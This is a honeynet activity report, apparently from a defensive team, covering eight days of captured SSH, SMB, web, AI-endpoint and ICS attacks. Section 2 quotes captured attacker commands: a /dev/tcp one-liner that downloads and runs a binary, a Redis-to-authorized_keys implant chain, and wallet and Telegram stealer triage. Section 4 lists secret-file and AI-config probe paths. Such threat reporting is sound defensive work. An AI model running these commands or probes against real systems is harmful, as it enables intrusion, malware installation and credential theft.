---
title: "Eight days on a 30-service honeynet"
date: 2026-10-10
summary: "What actually knocks, and what it does once inside. A cross-protocol activity report from the honey-dip T-Pot honeynet, 2 to 10 October 2026: 4.44M events, 657,626 honeypot interactions, 5,401 unique source IPs."
tags: ["honeypot", "t-pot", "threat-intel", "ssh", "smb", "ics", "mirai", "blue-team"]
classification: "TLP:CLEAR"
draft: true
---

*What actually knocks, and what it does once inside.*
honey-dip T-Pot honeynet · 2 to 10 October 2026 (UTC) · 3 sensors, 1 hive

| 4.44M | 657,626 | 5,401 | 76% |
|---|---|---|---|
| hive events recorded (4,439,545) | honeypot interactions after filtering | unique source IPs | of SSH sessions from one operator |

> **Handling note.** Counts and analysis exclude our own admin, VPN and test
> traffic (seven known addresses plus the WireGuard mesh). Source IP addresses
> have been withheld; attacker infrastructure is described by network, country and
> behaviour only. Credentials and commands are shown as captured. No attacker
> infrastructure was contacted to produce this. Published 2026-10-10.

## The setup, at a glance

honey-dip is a distributed [T-Pot](https://github.com/telekom-security/tpotce)
honeynet: three disposable cloud sensors shipping events over a WireGuard mesh to
a central Elasticsearch hive.

| 4,439,545 | 657,626 | 5,401 | 3 |
|---|---|---|---|
| total hive events, 2 to 10 Oct 2026 | honeypot interactions | unique source IPs | cloud sensors on a WireGuard mesh |

- **sensor01** — Siemens S7-300 ICS persona plus a broad honeypot set.
- **sensor02** — the general malware and Android sensor.
- **sensor03** — presented a Citrix ADC.

Stripping passive sensors (Suricata, P0f, Fatt, NGINX) and our own traffic from the
4,439,545 recorded events leaves 657,626 honeypot interactions from 5,401 unique
source IPs. That is the subject of this report. Not all of those sources are
hostile: around 900 are self-declared research scanners (ONYPHE, Censys, Driftnet,
Shadowserver and similar) that touch the same honeypots; Section 7 separates them
out.

> **One caveat shapes every number.** Exposure windows differ. sensor01's full
> 30-honeypot spread was internet-reachable for only about 11.5 hours on 2 October
> before it was narrowed to the ICS and malware profile. SSH, SMB, HTTP(S), ADB and
> the ICS ports then stayed open for the full 6.5 to 8 days across sensors. A
> service that was open only half a day and still drew hundreds of IPs is arguably
> hotter than one open all week. The chart flags which is which.

**In this report:** 1 SSH is a firehose, and one network is most of it · 2 What the
hands-on-keyboard SSH sessions did · 3 SMB is pure volume; MSSQL is a dictionary ·
4 Web: secret hunting, AI endpoints, a few CVEs · 5 RDP, VoIP, mail and printers ·
6 The ICS persona: who probes a fake S7-300 · 7 Where it all comes from ·
8 Takeaways for defenders

---

## Who knocked on what

![Unique source IPs per exposed service](services-unique-ips.png)

> **How to read this.** The grey bars were exposed for roughly 11.5 hours; the blue
> bars for 6.5 to 8 days. The Honeytrap catch-all reached 2,069 IPs in half a day,
> which is the clearest evidence in the data that every port on the internet is
> scanned constantly.

---

## 1. SSH is a firehose, and one network is most of it

| 1,519 | 303,095 | 60,988 | 76% |
|---|---|---|---|
| unique IPs on SSH (port 22) | SSH events | Cowrie sessions | 46,440 sessions from one operator |

SSH (port 22) drew 1,519 unique IPs and 303,095 events, by far the most engaged
service (the catch-all "any TCP port" honeypot aside). But the session volume is
wildly concentrated: of 60,988 Cowrie sessions, 46,440 (76%) came from a single
operator, AS198364 (Banatsync Srl), just 77 IPs packed into two /24 blocks in the
same ASN. This is one industrial-scale SSH brute-force farm running flat-out for
the whole window.

![SSH sessions per day, farm vs everyone else](ssh-sessions-by-day.png)

*Sensor01 plus sensor02, UTC days; the per-day labels sum to 60,986, two short of
the session total.*

> **What the farm does.** It is almost pure brute force: 46,184 failed logins, a
> handful of successes, and on success it runs exactly one command,
> `uname -s -v -n -r -m`, then leaves. It is harvesting valid credentials and box
> fingerprints for a later stage, not deploying on contact.

> **Boring, and completely normal.** Everything automated in this section is
> boring. It is the usual background noise of the internet, the kind any system
> sees the moment it goes live with SSH exposed and no firewall in front of it. It
> starts within minutes, it never stops, and none of it is aimed at us in
> particular. It dominates the numbers, but it is not where the interesting
> activity is. That starts in Section 2, with the few sessions where a human or a
> purpose-built toolkit actually did something.

### Credentials: the 2026 edition of the same old list

Across all SSH, 59,742 password login attempts (59,201 failed, 541 "successful"
against Cowrie's permissive auth), plus 99 public-key logins. The top of the list
is depressingly familiar:

| Top usernames | Top passwords | Top username:password pairs |
|---|---|---|
| root (10,952) | 123456 (1,807) | root:password (855) |
| admin (2,220) | password (1,338) | admin:admin (122) |
| ubuntu (965) | 123 (645) | root:123456 (95) |
| user (632) | 1234 (532) | root:root (94) |
| deploy (442) | 12345678 (388) | root:admin (78) |
| test (330) | admin (331) | user:user (76) |
| debian (227) | P@ssw0rd (203) | root:1234 (71) |

Note the cloud-native drift: `deploy`, `ubuntu`, `azureuser`, `ethdocker`,
`postgres` and `git` all rank highly. These lists are tuned for cloud VMs and CI
boxes, not home routers. `Tronlong` (216) is an embedded/SBC vendor default.

### Client fingerprints tell you who is automated

By SSH client banner, 57,132 `SSH-2.0-Go` sessions dominate (Go-based mass
scanners and brute tools). Next comes PuTTY (two pinned versions, used by the
hands-on-keyboard actors), then a long tail of research scanners declaring
themselves: `ZGrab`, `Nmap-SSH2-Hostkey`, `Fingerprintx` and `makiko` (a Rust SSH
client library). Two HASSH values (`0a07365c…` and `16443846…`) cover 51,667 key
exchanges, almost all from `SSH-2.0-Go`, a tight automation signature.

---

## 2. What the hands-on-keyboard SSH sessions did

Only 431 of 60,988 sessions typed any command at all. The rest were pure
credential stuffing. Those 431 are where the intent lives. The recurring
playbooks:

**A. Recon-only fingerprinting** *(most common).* Variants of
`uname -s -v -n -r -m`, `/bin/uname …`, busybox probes, `cat /proc/cpuinfo`,
`head -1 /proc/version`. Pure "what did I land on?" triage, and the farm's entire
post-auth behaviour.

**B. The "MikroTik / crypto-wallet / Telegram" sweep** *(5+ IPs, recurring).*

```
# MikroTik RouterOS check
/ip cloud print
ifconfig; uname -a; cat /proc/cpuinfo
# kill rival miners?
ps | grep '[Mm]iner'; ps -ef | grep '[Mm]iner'
ls -la ~/.local/share/TelegramDesktop/tdata ... /dev/ttyGSM* /var/spool/sms/*
# Telegram desktop artifact hunt
locate D877F783D5D3EF8Cs
```

This is credential, wallet and session-stealer triage. It checks for MikroTik, for
existing miners, for Telegram Desktop session data (`tdata`) and for GSM/SMS
gateway hardware. One script, many source IPs: a shared toolkit.

**C. Downloader one-liners via `/dev/tcp`.** A single actor opened a burst of these
over about an hour:

```
nohup bash -c "exec 6<>/dev/tcp/<peer>/60112 && echo -n 'GET /linux' >&6
 && cat 0<&6 > /tmp/<rand> && chmod +x /tmp/<rand> && /tmp/<rand> <tag>"
```

Each one opens an outbound TCP connection, pulls a binary, marks it executable and
runs it; no shell is handed back, so this is a dropper, not a reverse shell. Across
72 sessions it pulled from 15 distinct peer IPs on ports 60109 to 60145. The twist:
it authenticated with an SSH public key, not a password.

### The Redis to SSH-key cross-protocol pivot (most interesting single actor)

The same actor is the standout. It hit both the Redis honeypot (6379) and the SSH
honeypot, and the two are linked. The complete chain was captured end to end
across two honeypots:

| Step 1 · Redis | Step 2 · Redis | Step 3 · SSH | Step 4 · SSH |
|---|---|---|---|
| **Unauthenticated RCE setup** — `CONFIG SET dir /root/.ssh/`, `dbfilename authorized_keys`, `SET x "<ssh-rsa key>"`, `save` | **Key implant and extras** — public key written to `authorized_keys`. Also tried `MODULE LOAD /tmp/exp.so` and `SLAVEOF` replication poisoning toward its 15 peers. | **Key-auth login** — logged in with the same key, 72 logins. Fingerprint `08:7f:9f:39:…:50:08` | **Second-stage pull** — `/dev/tcp` binary fetches from the same 15 peers. |

Full key fingerprint: `08:7f:9f:39:72:34:9e:c3:66:17:5b:f0:a8:7c:50:08`. The key
comment was `root@localhost.localdomain`. The `/dev/tcp` peers double as the
`SLAVEOF` master list (the same 15 IPs), which suggests a peer-to-peer or
load-balanced fetch infrastructure rather than a single C2.

### Payload-delivery sessions

The sessions that uploaded or downloaded real malware map onto the families in the
companion malware report:

- **RedTail cryptominer** (`setup.sh`, `clean.sh` and 5 CPU builds,
  `redtail.{x86_64,i686,arm7,arm8,riscv}`). The single most-repeated upload set, 11
  times, from Dutch and German hosting providers.
- **XorDDoS** (`skhqwensw`), **Prometei** (`sshd`, `upnpsetup`, `zsvc` plus a
  Windows kit: `sqhost.exe`, `rdpcIip.exe`, `7z.*`, `updates?.7z`), **Panchan**
  (`sshd`, `xinetd`), and a **Perl IRC DDoS bot** (`dred`) pulled from a US-hosted
  VPS.
- A recurring **SCP-over-sacrificial-key downloader**. Sessions echo a throwaway
  OpenSSH private key and an SSH config to disk, then run
  `scp -s … dlr@<staging host>:sh out_sh` to pull the next stage. The actor's own
  key comment is `dlr@sftp`, the same `dlr@` SFTP downloader seen tagging payloads
  `cve_2024_4577` on the web honeypots (see Section 4).

---

## 3. SMB is pure volume; MSSQL is a password dictionary

| 313,268 | 542 | 94,703 | 7,569 |
|---|---|---|---|
| Dionaea events on SMB (445) | unique IPs on SMB | events from one Indian Jio address | DoublePulsar attempts, from 6 IPs |

SMB (445) was the biggest service by raw events: 313,268 Dionaea events from 542
IPs. Four IPs account for most of it (one Indian Jio address alone produced 94,703
events), which means relentless EternalBlue-style scanning and exploit attempts.
The 19 WannaCry variants in the malware set all arrived here. Suricata
independently logged 7,569 DoublePulsar backdoor-install attempts from 6 IPs on 9
to 10 October. That is WannaCry's propagation mechanism, still alive in 2026.

MSSQL (1433) drew only 24 IPs but 5,338 events, almost all `sa` login attempts
cycling a password dictionary (`sa:P@ss123`, `sa:Passw0rd520`, `sa:sa@2014`,
hundreds of variants). Classic SQL-Server-on-the-internet brute force.

- **MySQL (3306):** `root`, `sa` and `admin` against 15 IPs.
- **FTP (21):** 166 IPs, mostly `anonymous` logins and scanner banners (`MGLNDD_…`
  is masscan's FTP probe).

---

## 4. Web: everyone is hunting secrets and a handful of CVEs

Three honeypots covered HTTP and HTTPS: Tanner on 80, h0neytr4p on 443 and 2087,
Wordpot on 8080, plus CitrixHoneypot on sensor03's 443. The dominant behaviour
across all of them is secret-file enumeration, the modern replacement for
vulnerability scanning:

```
/.env  /.env.local  /.env.production  /.env.backup  /.env.save  /config.json
/docker-compose.yml  /appsettings.json  /credentials.json  /secrets.yaml
/.git/config  /terraform.tfvars  /terraform.tfstate  /aws credentials ...
```

| 543 | 225 |
|---|---|
| h0neytr4p hits classified as `env_config_file` | hits classified as `git_config` harvesting |

Bots are scraping for leaked cloud keys, database credentials and Terraform state.
If you leak a `.env`, it is found in minutes.

### The newest trend: AI and LLM endpoint probing

A small but notable slice went hunting for AI-agent and LLM credentials, a
category that barely existed a year ago:

```
# Model Context Protocol servers (23 + 17 + 11 + 11 hits)
/mcp  /mcp/  /api/mcp  /sse
/.claude/settings.json  /.claude/settings.local.json  /.claude.json
/.cursor/mcp.json  /.vscode/mcp.json  /.codeium/windsurf/mcp_config.json
/claude_desktop_config.json  /.config/Claude/claude_desktop_config.json
/v1/chat/completions  /v1/models  /openai_key.txt  /anthropic/config.json
/n8n/.env  /flowise/.env  /llm/credentials
```

> **Why it matters.** The `/mcp`, `/sse` and `*/mcp.json` probes are scanners
> looking for exposed Model Context Protocol servers (the connective tissue of AI
> agents) and for local AI-tool config files that may hold API keys. This is
> reconnaissance for an attack surface most organisations do not yet inventory.

### Actual exploit attempts, not just enumeration

| CVE / family | What hit | Notes |
|---|---|---|
| **CVE-2024-4577** | PHP-CGI argument injection | The `dlr@` SCP-downloader actor delivered this via Tanner POST bodies: base64 `<?php shell_exec(base64_decode(...))` running the same `dlr@` key-based fetch seen on SSH. 70 events, 12 IPs. |
| **CVE-2021-41773 / 42013** | Apache path traversal | Handful of IPs. Old but still swept. |
| **AndroxGh0st** | The `.env` / Laravel scanner | Its signature `0x[]=androxgh0st` POST appeared on Tanner and CitrixHoneypot. |
| **MCP / `__proto__` probes** | `CveSweep` multipart bodies with `"$1:__proto__:then"` | Prototype-pollution payloads: newer JS-framework RCE sweeps. |

CitrixHoneypot (sensor03) also saw the Citrix-specific `/logon/LogonPoint/custom/…`
and `/vpn/pluginlist.xml` paths (Citrix Gateway version fingerprinting; these are
not the CitrixBleed exploit route), plus an ONVIF camera SOAP probe and GraphQL
introspection (`IntrospectionQuery`).

---

## 5. RDP, VoIP, mail, printers: the quieter protocols

- **RDP (3389)** — *27 IPs · 5,326 events.* Only one IP actually attempted NLA auth
  (251 times). It leaked NetNTLM hashes in the process (the RDP honeypot logs the
  NTLM exchange in hashcat format): username `45d44ccdce9c`, `WORKGROUP`, full
  hashcat-format lines logged. The rest were bare connect and disconnect scans.
  One client banner was the telltale `Cookie: mstshash=hello`, a scanner's probe
  cookie (Nmap's equivalent uses `mstshash=nmap`).
- **SIP / VoIP (5060)** — *29 IPs · 1,035 events.* Mostly `INVITE` floods dialling
  one US number with and without a 9 outside-line prefix, the standard
  dial-through test that precedes toll fraud, plus `REGISTER` brute force.
  User-agents include `friendly-scanner` (sipvicious), `VOIP`, and spoofed
  Linksys-SPA942, Grandstream and Asterisk strings.
- **SMTP (25/587)** — *16 IPs.* `EHLO masscan`, `STARTTLS` probing and open-relay
  tests.
- **Printers** — IPP (631) drew Palo Alto Cortex Xpanse and zgrab research scans.
  Miniprint (9100) got PJL `@PJL` / UEL (`<ESC>%-12345X`) probes.
- **Honeytrap catch-all TCP** — *2,069 IPs.* A huge port spread (4444, 7777, 9443,
  34567, 1880, 50050, 5555 and more) in sensor01's 11.5-hour window alone, the
  clearest proof that every port is scanned constantly. Ports 34567 (Dahua DVR),
  1880 (Node-RED), 50050 (Cobalt Strike default team-server port) and 5555 all
  drew structured probes.

---

## 6. The ICS persona: who probes a fake Siemens S7-300

The most research-interesting surface. sensor01 presented a Siemens SIMATIC S7-300
(Conpot) with S7comm (102), SNMP (161) and a spread of other ICS protocols. Over
the window, 110 IPs probed S7comm (102) and 79 probed SNMP (161).

### S7comm (TCP 102): real protocol-level interrogation

Decoding the raw S7comm and COTP requests (a static parse of the captured bytes)
shows these were not blind TCP scans. They spoke the protocol correctly:

| S7 operation | Requests | Unique IPs |
|---|---|---|
| COTP connection request (dst TSAP `0x0102`, rack 0 slot 2) | 49 | 48 |
| S7 "setup communication" | 37 | 37 |
| S7 userdata: read SZL `0x001c` (component ID: vendor, serial, plant name) | 35 | 35 |
| S7 userdata: read SZL `0x0011` (module ID: order number, firmware) | 40 | 37 |

SZL `0x0011` and `0x001c` are exactly the records a tool like `plcscan` or Nmap's
`s7-info.nse` reads to fingerprint a PLC's model, firmware and plant identifier. 37
distinct IPs ran a correct S7 handshake and asked our fake PLC "what are you?" Much
of that is the internet's standing ICS crawl: Shodan, Censys, Shadowserver and
ONYPHE all run S7 crawlers that perform exactly this handshake and SZL read.
Whoever runs them, a cloud-hosted fake PLC was correctly interrogated at the
protocol level within hours, and anyone who wants that inventory can buy it.

> **Known residual tell.** Conpot answers SZL `0x0011` with a single short record,
> so Nmap's `s7-info` errors out. This is a scanner fingerprint we did not fully
> close.

### SNMP (161): the persona held up

79 IPs issued SNMP gets. They asked for the `sysDescr`, `sysName`, `sysObjectID`
and the physical-entity table, and got back our grounded persona:

```
Siemens, SIMATIC S7, CPU 315-2 PN/DP, 6ES7 315-2EH13-0AB0, HW: 3, FW: V2.6
sysName: PLC-01
```

The most requested OID was `1.3.6.1.2.1.1.1.0` (sysDescr, 69 times), followed by
the printer and entity MIBs that scanners use to confirm a device model.

### Other ICS protocols probed

Guardian-AST tank gauges (10001) got the classic `I20100` in-tank-inventory query,
and our Conpot answered with a fake fuel-tank table. IEC 60870-5-104 (2404),
Kamstrup meters (1025), IPMI (623) and a Kamstrup management probe all drew a
handful of IPs.

> **Takeaway.** ICS-aware scanning is routine and broad. Even a cloud-hosted fake
> PLC gets correct protocol-level interrogation within hours.

---

## 7. Where it all comes from

By unique source IP the top origins were the US, UK, France and Germany.

> **Source country is not attacker location.** These countries show where the
> connecting IP is hosted, nothing more. Attackers route through proxy chains,
> VPNs, rented VPSs and compromised devices, so the last hop that reached the
> honeynet is rarely where the operator sits. The true origin of most of this
> activity is unknown, and nothing in this report should be read as attributing it
> to a country.

**Unique source IPs by country** (top seven; last-hop hosting location only, true
origins are largely unknown):

| Country | Unique source IPs |
|---|---|
| United States | 2,091 |
| United Kingdom | 493 |
| France | 319 |
| Germany | 301 |
| Netherlands | 188 |
| Belgium | 171 |
| Singapore | 115 |

The ASN view is more honest. Three groups stand out, plus the rented cloud that
everyone uses:

| Research scanners | Abuse-heavy hosting | Compromised-device noise |
|---|---|---|
| Benign-ish. They declare themselves and account for part of the US skew. ONYPHE (574), Censys (154), Driftnet (143), Shadowserver-style. | Where the hostile volume came from. AS198364 Banatsync (77 IPs, the SSH farm), AS25369 Hydra Communications (400), per-campaign hosters from the malware report: Newserverlife, DELUXHOST, TechTies, Storm Industries. | Infected boxes, not operators. They dominate SMB and EternalBlue volume. Residential and telco ASNs: Jio, PLDT, Tata, Telkom. |

Rented cloud is the fourth group and the largest by IP count: Google Cloud (747)
and Akamai Connected Cloud (Linode) VPSs, with the busiest single Linode address
touching 10 different honeypots. A cloud ASN says nothing about who rented the
box, so none of this is attributable to the provider; it is classic rented-VPS
scanning and explains most of the rest of the US skew.

---

## 8. Takeaways for defenders

1. **Credential brute force is still the number one commodity threat, and it is
   concentrated.** Blocking a handful of abusive ASNs removes most of the volume.
   Key-only SSH defeats the brute force outright; it does not stop a key implanted
   through another service, as the Redis chain in Section 2 shows.
2. **Exposure is instant.** Every service drew structured, protocol-aware probes
   within hours, including a fake ICS PLC and brand-new MCP and AI endpoints. There
   is no "too obscure to be found".
3. **Secret-file scraping has replaced vulnerability scanning as the default web
   attack.** A leaked `.env`, `.git/config` or `terraform.tfstate` is found and
   used faster than you can rotate it.
4. **Watch the new surface.** `/mcp`, `/sse` and AI-tool config files are now being
   swept. If you run MCP servers or local AI tooling, inventory and firewall them
   now, before the exploitation catches up to the reconnaissance.
5. **Cross-protocol correlation pays off.** The single most complete attack we
   captured (the Redis key implant followed by the SSH downloader chain) was only
   legible because the hive indexed every honeypot together and let us pivot on
   one source IP.

---

## Appendix: numbers and method

| | |
|---|---|
| **Window** | 2026-10-02 08:57 UTC to 2026-10-10 07:14 UTC (partial first and last days). |
| **Totals** | 4,439,545 hive events. After removing passive sensors (Suricata, P0f, Fatt, NGINX) and our own traffic: 657,626 honeypot interactions from 5,401 unique source IPs. |
| **Exposure windows** | sensor01 full honeypot spread about 11.5 h on 2 Oct, then ICS and malware profile. SSH, SMB, HTTP(S), ADB and ICS open 6.5 to 8 days across sensors. |
| **Excluded as self-traffic** | Our own admin, VPN and test addresses (seven in total), the three sensor public IPs, and the internal WireGuard mesh. |
| **Charts** | Regenerate from `reports/tools/charts-activity.py` against the aggregate file `samples/report-work/chartdata.json` (counts only, no IPs). |
| **Reproduce a figure** | From the offline dataset, for example: `zcat events/*.ndjson.gz \| jq -c 'select(._source.type=="Cowrie")'` |
